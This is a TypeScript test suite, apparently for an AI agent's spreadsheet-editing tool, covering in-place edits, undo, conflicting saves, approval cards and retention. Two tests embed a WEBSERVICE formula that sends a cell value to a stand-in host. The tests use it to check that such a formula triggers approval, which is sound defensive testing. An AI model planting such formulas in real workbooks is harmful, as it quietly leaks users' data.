import assert from 'node:assert/strict';
import { chmodSync, readFileSync, readdirSync, renameSync, writeFileSync } from 'node:fs';
import { basename, join } from 'node:path';
import { type TestContext, test } from 'node:test';
import type { JsonObject } from '@xinu/proto';
import { textAt } from '../../src/tools/files/parts.ts';
import { XinuError } from '../../src/errors.ts';
import { refusedWith, said, words } from '../support/core-tools.ts';
import { watchFaults } from '../../src/engine/fault.ts';
import { jobs } from '../../src/engine/registry.ts';
import { dayOf, ownerZone } from '../../src/engine/zone.ts';
import { noteNight } from '../../src/retention/night.ts';
import { soon, until } from '../support/engine-start.ts';
import { oneSheet } from '../fixtures/workbooks/book.ts';
import { oneDisk } from '../support/mac-disk.ts';
import {
  DEARER,
  type Edits,
  type Meanwhile,
  PRICES,
  digest,
  editTools,
  isDearer,
  made,
} from './support/edits.ts';

const THEIRS = Buffer.from('what another program saved');
const COPY = /^prices \(edited \d{4}-\d\d-\d\d\)\.xlsx$/;
test('publish.swap: an edit takes the place of the file, says each line, and can be taken back', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const c = await x.edit(w, x.path('prices.xlsx'));
  const answer = made(c);
  assert.equal(answer['state'], 'done');
  assert.deepEqual(x.names(), ['prices.xlsx']);
  assert.equal(answer['tag'], digest(x.bytes('prices.xlsx')));
  assert.ok(await isDearer(x.bytes('prices.xlsx')));
  const lines = answer['diff'] as JsonObject[];
  assert.deepEqual(
    lines.map((l) => [l['ref'], l['row'], l['column'], l['before'], l['after']]),
    [
      ['B2', 'Tea', 'Price', '4', '5'],
      ['B4', 'Total', 'Price', '10', ''],
    ],
  );
  const a = x.actionOf(c);
  assert.deepEqual(
    [a.state, a.receiptLevel, a.facts.store?.access],
    ['confirmed', 'read_back', 'only_owner'],
  );
  assert.deepEqual(
    x.edits().map((r) => [r['kind'], r['state'], r['before_tag'], r['after_tag'], r['action_id']]),
    [['in_place', 'settled', digest(PRICES), digest(x.bytes('prices.xlsx')), a.id]],
  );

  const back = made(await x.call(w, 'sheet', { op: 'undo', editId: answer['editId'] ?? '' }));
  assert.equal(back['state'], 'done');
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
  assert.deepEqual(
    x.edits().map((r) => r['state']),
    ['undone', 'settled'],
  );
  refusedWith(await x.call(w, 'sheet', { op: 'undo', editId: answer['editId'] ?? '' }), 'conflict', /undone/);
});

test('publish.swap: the notice with Undo puts back the workbook as well', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  made(await x.edit(await x.p.atWork(), x.path('prices.xlsx')));
  assert.equal(x.notices('files_changed').length, 1);
  await x.undo();
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
});

test('publish.swap: undo of a file that was changed since gives the version before as a copy', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const { editId = '' } = made(await x.edit(w, x.path('prices.xlsx')));
  x.put('papers/prices.xlsx', THEIRS);
  const back = made(await x.call(w, 'sheet', { op: 'undo', editId }));
  assert.equal(back['state'], 'copy');
  assert.match(textAt(back, 'why'), /changed since/);
  assert.deepEqual(x.bytes('prices.xlsx'), THEIRS);
  const copy = x.names().find((n) => n.startsWith('prices (before ')) ?? assert.fail(x.names().join());
  assert.deepEqual(x.bytes(copy), PRICES);
});

test('publish.crossed: 4 of 4 saves of another program stand at the path, and the edit is a copy', async (t) => {
  const cases: [name: string, state: string, at: (path: string) => Meanwhile][] = [
    ['before the exchange', 'conflict', (path) => ({ before: once(() => writeFileSync(path, THEIRS)) })],
    [
      'between the exchange and the check',
      'conflict',
      () => ({ after: once(({ temporary }) => writeFileSync(temporary, THEIRS)) }),
    ],
    [
      'through an open handle after it',
      'conflict',
      () => {
        let displaced = '';
        return {
          after: once(({ temporary }) => void (displaced = temporary)),
          paused: () => writeFileSync(displaced, THEIRS),
        };
      },
    ],
    [
      'by a rename after it',
      'overwritten',
      (path) => ({
        paused: () => {
          writeFileSync(`${path}.tmp`, THEIRS);
          renameSync(`${path}.tmp`, path);
        },
      }),
    ],
  ];
  for (const [name, state, at] of cases)
    await t.test(name, async (t) => {
      const meanwhile: Meanwhile = {};
      const x = await editTools(t, { meanwhile });
      x.put('papers/prices.xlsx', PRICES);
      Object.assign(meanwhile, at(x.path('prices.xlsx')));
      const w = await x.p.atWork();
      const answer = made(await x.edit(w, x.path('prices.xlsx')));
      assert.equal(answer['state'], state);
      assert.deepEqual(x.bytes('prices.xlsx'), THEIRS);
      const [copy = '', ...more] = x.names().filter((n) => n !== 'prices.xlsx');
      assert.deepEqual(more, [], 'and nothing else is left');
      assert.match(copy, COPY);
      assert.ok(await isDearer(x.bytes(copy)));
      assert.equal(answer['path'], x.path(copy));
      assert.deepEqual(
        x.edits().map((r) => [r['kind'], r['state'], r['path']]),
        [['copy', state, x.path(copy)]],
      );
    });
});

test('publish.crossed: a copy that is saved over as well, or that nobody can read, is not called written', async (t) => {
  for (const [second, state, says] of [
    ['crossed', 'overwritten', /saved over the copy as well/],
    ['unseen', 'settled', /could not be read again/],
  ] as const)
    await t.test(second, async (t) => {
      const x = await editTools(t);
      x.put('papers/prices.xlsx', PRICES);
      const w = await x.p.atWork();
      const { kept } = x.p.port('fileParts');
      const replace = kept.replace.bind(kept);
      let count = 0;
      t.mock.method(kept, 'replace', async (c: Parameters<typeof replace>[0]) => {
        await replace(c);
        return ++count === 1 ? 'crossed' : second;
      });
      const c = await x.edit(w, x.path('prices.xlsx'));
      const answer = made(c);
      assert.equal(count, 2);
      assert.equal(answer['state'], 'overwritten');
      assert.match(textAt(answer, 'why'), says);
      const { state: end, stateReason, receipt } = x.actionOf(c);
      assert.equal(end, 'confirmed');
      // What is saved over stands nowhere, and what nobody could read is looked for before the bot hears of it.
      if (second === 'crossed') assert.equal(receipt?.ref['part'], true);
      else assert.deepEqual([stateReason, receipt?.level], ['lookup', 'read_back'], words(c));
      assert.deepEqual(
        x.edits().map((r) => [r['kind'], r['state']]),
        [['copy', state]],
      );
    });
});

test('publish.copy: where the exchange is not sound the edit is a new file, and the answer says why', async (t) => {
  const cases: [string, RegExp, Parameters<typeof editTools>[1], ((x: Edits) => void)?][] = [
    ['a disk without the exchange', /cannot exchange/, { volumes: oneDisk('exfat') }],
    [
      'a cloud folder, as is a file that lies there alone',
      /iCloud keeps a copy/,
      { place: () => ({ shared: false, othersRead: false, copiedBy: 'iCloud' }) },
    ],
    ['a lock file of Excel', /open in another program/, {}, (x) => x.put('papers/~$prices.xlsx', 'somebody')],
    [
      'a lock file of LibreOffice',
      /open in another program/,
      {},
      (x) => x.put('papers/.~lock.prices.xlsx#', ''),
    ],
    ['a protected file', /protected against changes/, {}, (x) => chmodSync(x.path('prices.xlsx'), 0o444)],
  ];
  for (const [name, why, o, prepare] of cases)
    await t.test(name, async (t) => {
      const x = await editTools(t, o);
      x.put('papers/prices.xlsx', PRICES);
      prepare?.(x);
      const w = await x.p.atWork();
      let c = await x.edit(w, x.path('prices.xlsx'));
      if (c.wait !== undefined) c = await x.answer(w, c);
      const answer = said(c);
      assert.equal(answer['state'], 'copy', words(c));
      assert.match(textAt(answer, 'why'), why);
      assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
      const copy = x.names().find((n) => COPY.test(n)) ?? assert.fail(x.names().join());
      assert.ok(await isDearer(x.bytes(copy)));
    });

  await t.test('when it was asked for, and again on the same day', async (t) => {
    const x = await editTools(t);
    x.put('papers/prices.xlsx', PRICES);
    const w = await x.p.atWork();
    for (const end of [')', ' 2)']) {
      const answer = made(await x.edit(w, x.path('prices.xlsx'), { ...DEARER, to: 'copy' }));
      assert.deepEqual([answer['state'], answer['why']], ['copy', undefined]);
      assert.ok(textAt(answer, 'path').endsWith(`${end}.xlsx`));
    }
    assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
  });

  await t.test('from a folder that is open for reading only, into the workspace', async (t) => {
    const x = await editTools(t);
    const path = x.put('archive/prices.xlsx', PRICES);
    await x.addFolder(join(x.owner, 'archive'), 'read', { label: 'Archive' });
    const w = await x.p.atWork();
    const answer = made(await x.edit(w, path));
    assert.match(textAt(answer, 'why'), /reading only/);
    assert.match(textAt(answer, 'path'), COPY);
    assert.ok(await isDearer(readFileSync(x.ws(w, textAt(answer, 'path')))));
    assert.deepEqual(readFileSync(path), PRICES);
  });
});

const OPEN_CHECK = /checked by hand in Excel and Numbers/;
test('publish.gate: until the check by hand a change goes into a copy, and a workbook of the owner stays', async (t) => {
  const x = await editTools(t, { workbooksChecked: false });
  x.put('papers/prices.xlsx', PRICES);
  x.put('papers/prices.csv', 'Item,Price\nTea,4\nBread,6\n');
  x.put('papers/disguised.csv', PRICES);
  const w = await x.p.atWork();
  const first = made(await x.edit(w, x.path('prices.xlsx')));
  assert.equal(first['state'], 'copy');
  assert.match(textAt(first, 'why'), OPEN_CHECK);
  assert.equal(first['first'], true);
  const copy = x.names().find((n) => COPY.test(n)) ?? assert.fail(x.names().join());
  assert.equal(textAt(first, 'path'), x.path(copy));
  assert.ok(await isDearer(x.bytes(copy)));
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);

  // The copy is the bot's own, so the next change goes into it and no second copy lies about.
  const cells = [{ ref: 'B3', value: { n: '7' } }];
  const second = made(await x.edit(w, x.path(copy), { changes: [{ op: 'set', sheet: 'Data', cells }] }));
  assert.deepEqual([second['state'], second['path'], second['why']], ['done', x.path(copy), undefined]);
  assert.ok(await isDearer(x.bytes(copy)), 'the first change is still there');
  made(await x.call(w, 'sheet', { op: 'undo', editId: textAt(second, 'editId') }));
  assert.equal(digest(x.bytes(copy)), first['tag']);
  // Once the owner has saved it, it is theirs like any other.
  const saved = oneSheet([
    ['Item', 'Price'],
    ['Coffee', 8],
  ]);
  x.put(`papers/${copy}`, saved);
  const third = made(await x.edit(w, x.path(copy)));
  assert.match(textAt(third, 'why'), OPEN_CHECK);
  assert.equal(third['first'], undefined, 'the owner has been told in this conversation');
  assert.deepEqual(x.bytes(copy), saved);

  const cased = made(await x.edit(w, x.path('disguised.csv')));
  assert.equal(cased['state'], 'copy', 'what a file is called does not count');
  assert.equal(cased['first'], true, 'the first one of this kind');
  assert.deepEqual(x.bytes('disguised.csv'), PRICES);
  const tag = await x.read(w, x.path('prices.csv'));
  const c = await x.call(w, 'sheet', {
    ...{ op: 'edit', source: { path: x.path('prices.csv') }, baseTag: tag },
    changes: [{ op: 'set', sheet: 'Sheet1', cells: [{ ref: 'B2', value: { n: '5' } }] }],
  });
  assert.equal(made(c)['state'], 'done');
  assert.equal(x.bytes('prices.csv').toString(), 'Item,Price\nTea,5\nBread,6\n');
});

test('publish.gate: a workbook that may be signed is changed in a copy, and so is that copy', async (t) => {
  const x = await editTools(t);
  const rows = [
    ['Rent', 900],
    ['Signature', 'ana example'],
  ];
  x.put('papers/lease.xlsx', oneSheet(rows));
  const before = x.bytes('lease.xlsx');
  const w = await x.p.atWork();
  const rent = (n: string): JsonObject => ({
    changes: [{ op: 'set', sheet: 'Data', cells: [{ ref: 'B1', value: { n } }] }],
  });
  const first = made(await x.edit(w, x.path('lease.xlsx'), rent('950')));
  const second = made(await x.edit(w, textAt(first, 'path'), rent('990')));
  for (const answer of [first, second]) {
    assert.equal(answer['state'], 'copy');
    assert.match(textAt(answer, 'why'), /nobody can tell whether the file is signed/);
  }
  assert.equal(x.names().length, 3);
  assert.deepEqual(x.bytes('lease.xlsx'), before);
  assert.equal(digest(x.bytes(basename(textAt(first, 'path')))), first['tag']);
});

test('publish.gate: a workbook that the bot made is its own, and one that others see still waits for a yes', async (t) => {
  let shared = false;
  const x = await editTools(t, { workbooksChecked: false, place: () => ({ shared, othersRead: false }) });
  const w = await x.p.atWork();
  const path = x.path('new.xlsx');
  const sheets = [{ name: 'Data', columns: [{ name: 'Price', type: 'number' }], rows: [[{ n: '4' }]] }];
  made(await x.call(w, 'sheet', { op: 'create', path, kind: 'xlsx', sheets }));
  const change = { changes: [{ op: 'set', sheet: 'Data', cells: [{ ref: 'A2', value: { n: '5' } }] }] };
  assert.equal(made(await x.edit(w, path, change))['state'], 'done');
  shared = true;
  x.put('papers/prices.xlsx', PRICES);
  const c = await x.edit(w, x.path('prices.xlsx'));
  assert.equal(c.wait?.needs, 'approval', words(c));
  assert.deepEqual([x.names(), x.bytes('prices.xlsx')], [['new.xlsx', 'prices.xlsx'], PRICES]);
});

test('publish.stale: a file that has changed since it was read stays as it is', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const baseTag = await x.read(w, x.path('prices.xlsx'));
  const theirs = Buffer.concat([PRICES, Buffer.from('')]);
  theirs[10] = (theirs[10] ?? 0) ^ 1;
  x.put('papers/prices.xlsx', theirs);
  const c = await x.call(w, 'sheet', {
    ...{ op: 'edit', source: { path: x.path('prices.xlsx') }, baseTag, ...DEARER },
  });
  refusedWith(c, 'conflict', /changed since it was read/);
  assert.deepEqual([x.names(), x.edits()], [['prices.xlsx'], []]);
});

test('publish.disk: a full disk stages nothing', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const baseTag = await x.read(w, x.path('prices.xlsx'));
  t.mock.method(x.p.port('quotas'), 'assertRoom', (what: string) => {
    if (what === 'files') throw new XinuError('disk_low', 'the disk is nearly full');
  });
  const c = await x.call(w, 'sheet', {
    ...{ op: 'edit', source: { path: x.path('prices.xlsx') }, baseTag, ...DEARER },
  });
  refusedWith(c, 'disk_low', /nearly full/);
  assert.deepEqual([x.names(), x.edits(), x.rows()], [['prices.xlsx'], [], []]);
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
});

test('publish.asks: a place that others can open brings a card with every line of the change, and a copy', async (t) => {
  const x = await editTools(t, {
    place: () => ({ shared: true, othersRead: false }),
  });
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const c = await x.edit(w, x.path('prices.xlsx'));
  assert.equal(c.wait?.needs, 'approval', words(c));
  const text = JSON.stringify(x.p.card(x.actionOf(c).id).body);
  assert.match(text, /Data B2 \(Tea, Price\): 4 → 5/);
  assert.match(text, /Data B4 \(Total, Price\): 10 → worked out anew when the file is opened/);
  assert.deepEqual([x.bytes('prices.xlsx'), x.edits()], [PRICES, []]);
  assert.match(text, /other people can open it/);
  assert.equal(said(await x.answer(w, c))['state'], 'copy');
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
});

test('publish.closed: a folder that the owner closes right before the exchange keeps its file as it was', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  t.after(() => watchFaults(null));
  let isClosed = false;
  watchFaults(async (point) => {
    if (point !== 'file_before_rename' || isClosed) return;
    isClosed = true;
    await x.p.route('POST /folders/{id}/close', { params: { id: x.folderId }, body: { clientOpId: 'op' } });
  });
  const c = await x.edit(await x.p.atWork(), x.path('prices.xlsx'));
  assert.ok(isClosed);
  refusedWith(c, 'not_found', /not open to you any more/);
  assert.deepEqual([x.bytes('prices.xlsx'), x.names(), x.edits()], [PRICES, ['prices.xlsx'], []]);
});

test('publish.closed: Undo gives nothing out of a folder that was closed since, and works when it is open again', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const { editId = '' } = made(await x.edit(w, x.path('prices.xlsx')));
  const before = readdirSync(x.ws(w, ''));
  await x.p.route('POST /folders/{id}/close', { params: { id: x.folderId }, body: { clientOpId: 'op' } });
  const c = await x.call(w, 'sheet', { op: 'undo', editId });
  refusedWith(c, 'policy_blocked', /not open for writing now/);
  assert.deepEqual([readdirSync(x.ws(w, '')), x.edits().length], [before, 1]);
  assert.ok(await isDearer(x.bytes('prices.xlsx')));
  await x.addFolder(x.path(''), 'write');
  assert.equal(made(await x.call(w, 'sheet', { op: 'undo', editId }))['state'], 'done');
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
});

test('publish.first: a new file is made also where nothing of the run has touched a file before', async (t) => {
  const x = await editTools(t);
  for (const [tool, path, more] of [
    [
      'sheet',
      'clubs.xlsx',
      { kind: 'xlsx', sheets: [{ name: 'A', columns: [{ name: 'x' }], rows: [['y']] }] },
    ],
    ['doc', 'letter.docx', { kind: 'docx', markdown: 'Dear neighbour,' }],
  ] as [string, string, JsonObject][]) {
    const w = await x.p.atWork();
    const answer = made(await x.call(w, tool, { op: 'create', path, ...more }));
    assert.equal(answer['state'], 'done');
    assert.ok(readFileSync(x.ws(w, path)).length > 0);
    await w.end();
  }
});

test('publish.closed: what lay in the workspace of an earlier run still comes back as a copy', async (t) => {
  const x = await editTools(t);
  const w = await x.p.atWork();
  await x.placed(w, 'prices.xlsx', PRICES, { origin: 'agent' });
  const { editId = '' } = made(await x.edit(w, 'prices.xlsx'));
  await w.end();
  const later = await x.p.atWork({ thread: w.run.threadId });
  const back = made(await x.call(later, 'sheet', { op: 'undo', editId }));
  assert.equal(back['state'], 'copy');
  assert.deepEqual(readFileSync(x.ws(later, textAt(back, 'path'))), PRICES);
});

test('publish.asks: a formula that would hand the new value to a service brings a card that names it', async (t) => {
  const x = await editTools(t);
  const rows = [['Price'], [4], [{ v: 1, f: '_xlfn.WEBSERVICE("https://a.example/?q="&A2)' }]];
  x.put('papers/prices.xlsx', oneSheet(rows));
  const w = await x.p.atWork();
  const changes = [{ op: 'set', sheet: 'Data', cells: [{ ref: 'A2', value: { n: '5' } }] }];
  const c = await x.edit(w, x.path('prices.xlsx'), { changes });
  assert.equal(c.wait?.needs, 'approval', words(c));
  const text = JSON.stringify(x.p.card(x.actionOf(c).id).body);
  assert.match(text, /hand the new values to the outside:.{1,6}- Data!A3 \(WEBSERVICE\)/);
  assert.deepEqual(said(await x.answer(w, c))['sends'], ['Data!A3 (WEBSERVICE)']);
});

test('publish.asks: a file that an app has opened while the owner was asked stays, and the change is a copy', async (t) => {
  const x = await editTools(t);
  const book = oneSheet([['Price'], [4], [{ v: 1, f: '_xlfn.WEBSERVICE("https://a.example/?q="&A2)' }]]);
  x.put('papers/prices.xlsx', book);
  const w = await x.p.atWork();
  const changes = [{ op: 'set', sheet: 'Data', cells: [{ ref: 'A2', value: { n: '5' } }] }];
  const c = await x.edit(w, x.path('prices.xlsx'), { changes });
  assert.equal(c.wait?.needs, 'approval', words(c));
  assert.equal(x.actionOf(c).target['path'], x.path('prices.xlsx'));
  x.put('papers/~$prices.xlsx', 'somebody');
  const answer = said(await x.answer(w, c));
  assert.equal(answer['state'], 'copy');
  assert.match(textAt(answer, 'why'), /open in another program/);
  assert.match(basename(textAt(answer, 'path')), COPY);
  assert.deepEqual(x.bytes('prices.xlsx'), book);
  assert.deepEqual(
    x.edits().map((r) => [r['kind'], r['state'], r['path']]),
    [['copy', 'settled', answer['path']]],
  );
});

test('publish.asks: a yes after midnight holds for the copy with the name that was allowed', async (t) => {
  const x = await editTools(t, { place: () => ({ shared: true, othersRead: false }) });
  for (const name of ['prices', 'other', 'third']) x.put(`papers/${name}.xlsx`, PRICES);
  const today = (): string => dayOf(x.p.clock.now(), x.p.read(ownerZone)).name;
  // Five minutes before the day ends for the owner.
  const { to } = dayOf(x.p.clock.now(), x.p.read(ownerZone));
  x.p.clock.set(to - 5 * 60_000 - x.p.clock.now());
  const before = today();
  const w = await x.p.atWork();
  const c = await x.edit(w, x.path('prices.xlsx'));
  const { path } = x.actionOf(c).target as { path: string };
  // Two more plans push the first one out.
  for (const name of ['other', 'third']) await x.edit(await x.p.atWork(), x.path(`${name}.xlsx`));
  x.p.clock.set(10 * 60_000);
  assert.notEqual(today(), before);
  const answer = said(await x.answer(w, c));
  assert.deepEqual([answer['state'], answer['path']], ['copy', path]);
  assert.ok(await isDearer(x.bytes(basename(path))));
});

/** The next exchange is made, and nobody can read afterwards what stands there. */
function unreadOnce(t: TestContext, x: Edits, then: () => void = () => undefined): void {
  const { kept } = x.p.port('fileParts');
  const replace = kept.replace.bind(kept);
  t.mock.method(kept, 'replace', async (c: Parameters<typeof replace>[0]) => {
    await replace(c);
    then();
    return 'unseen';
  });
}
test('publish.unseen: a file that nobody can read after the exchange is looked for before it is called done', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  unreadOnce(t, x);
  const c = await x.edit(w, x.path('prices.xlsx'));
  assert.equal(c.isError, false, words(c));
  assert.match(textAt(said(c), 'why'), /could not be read again/);
  assert.match(words(c), /it was looked up since: it was done/);
  const { state, stateReason, receiptLevel } = x.actionOf(c);
  assert.deepEqual([state, stateReason, receiptLevel], ['confirmed', 'lookup', 'read_back']);
  assert.deepEqual(
    x.edits().map((r) => r['state']),
    ['settled'],
  );
  await w.end();
});

test('publish.unseen: one that somebody has saved over since stays not known, however often it is looked for', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  unreadOnce(t, x, () => writeFileSync(x.path('prices.xlsx'), THEIRS));
  let isOver = false;
  const edit = x.edit(w, x.path('prices.xlsx')).finally(() => {
    isOver = true;
  });
  // Up to the exchange the files take real time, in which none of the edit's own may pass.
  const isOpen = (): boolean =>
    x.p.read((r) => r.prepare("SELECT 1 FROM actions WHERE state = 'unconfirmed'").all()).length > 0;
  await until('the engine asks what became of it', () => isOver || isOpen(), 60_000);
  await soon(x.p, 'the bot hears of it', () => isOver, 1000);
  const c = await edit;
  assert.match(words(c), /nobody knows whether it was done/);
  const { id, state } = x.actionOf(c);
  assert.equal(state, 'unconfirmed');
  // The upkeep and one more look find what somebody else has saved, which says nothing of the edit.
  await x.p.clock.advance(11 * 60_000);
  const again = x.p.port('effects').reconcile(id);
  await x.p.clock.advance(60_000);
  await again;
  assert.equal(x.p.action(id).state, 'unconfirmed');
  assert.deepEqual(x.bytes('prices.xlsx'), THEIRS);
  assert.equal(x.edits().length, 1, 'it is known for as long as somebody asks');
  await w.end();
});

test('publish.kept: after 30 days only ids, digests and days are left of an edit', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const { editId = '' } = made(await x.edit(w, x.path('prices.xlsx')));
  await w.end();
  const DAY = 24 * 60 * 60_000;
  x.p.clock.set(29 * DAY);
  await x.p.clock.advance(11 * 60_000);
  assert.notEqual(x.edits()[0]?.['path'], '');
  x.p.clock.set(2 * DAY);
  noteNight({ store: () => x.p.f.store ?? assert.fail() }, x.p.clock.now(), x.p.clock.now());
  await x.p.clock.advance(11 * 60_000);
  await until('the upkeep', () => x.edits()[0]?.['path'] === '');
  const [row] = x.edits();
  assert.deepEqual([row?.['path'], row?.['diff'], row?.['labels'], row?.['earlier']], ['', '[]', '{}', null]);
  assert.equal(row?.['before_tag'], digest(PRICES));
  const later = await x.p.atWork({ thread: w.run.threadId });
  refusedWith(await x.call(later, 'sheet', { op: 'undo', editId }), 'not_found', /not kept any more/);
});

test('publish.kept: a clock that jumps ahead and comes back ends no Undo', async (t) => {
  const x = await editTools(t);
  x.put('papers/prices.xlsx', PRICES);
  const w = await x.p.atWork();
  const { editId = '' } = made(await x.edit(w, x.path('prices.xlsx')));
  await w.end();
  const YEAR = 365 * 24 * 60 * 60_000;
  await x.p.clock.jump(YEAR);
  await (jobs.get('documents.upkeep') ?? assert.fail()).fn();
  await x.p.clock.jump(-YEAR);
  assert.equal(x.edits()[0]?.['path'], x.path('prices.xlsx'));
  const later = await x.p.atWork({ thread: w.run.threadId });
  made(await x.call(later, 'sheet', { op: 'undo', editId }));
  assert.deepEqual(x.bytes('prices.xlsx'), PRICES);
});

/** Of a hook that must act on the first exchange alone, as the copy is published too. */
function once<A extends unknown[]>(fn: (...a: A) => void): (...a: A) => void {
  let isDone = false;
  return (...a) => {
    if (isDone) return;
    isDone = true;
    fn(...a);
  };
}
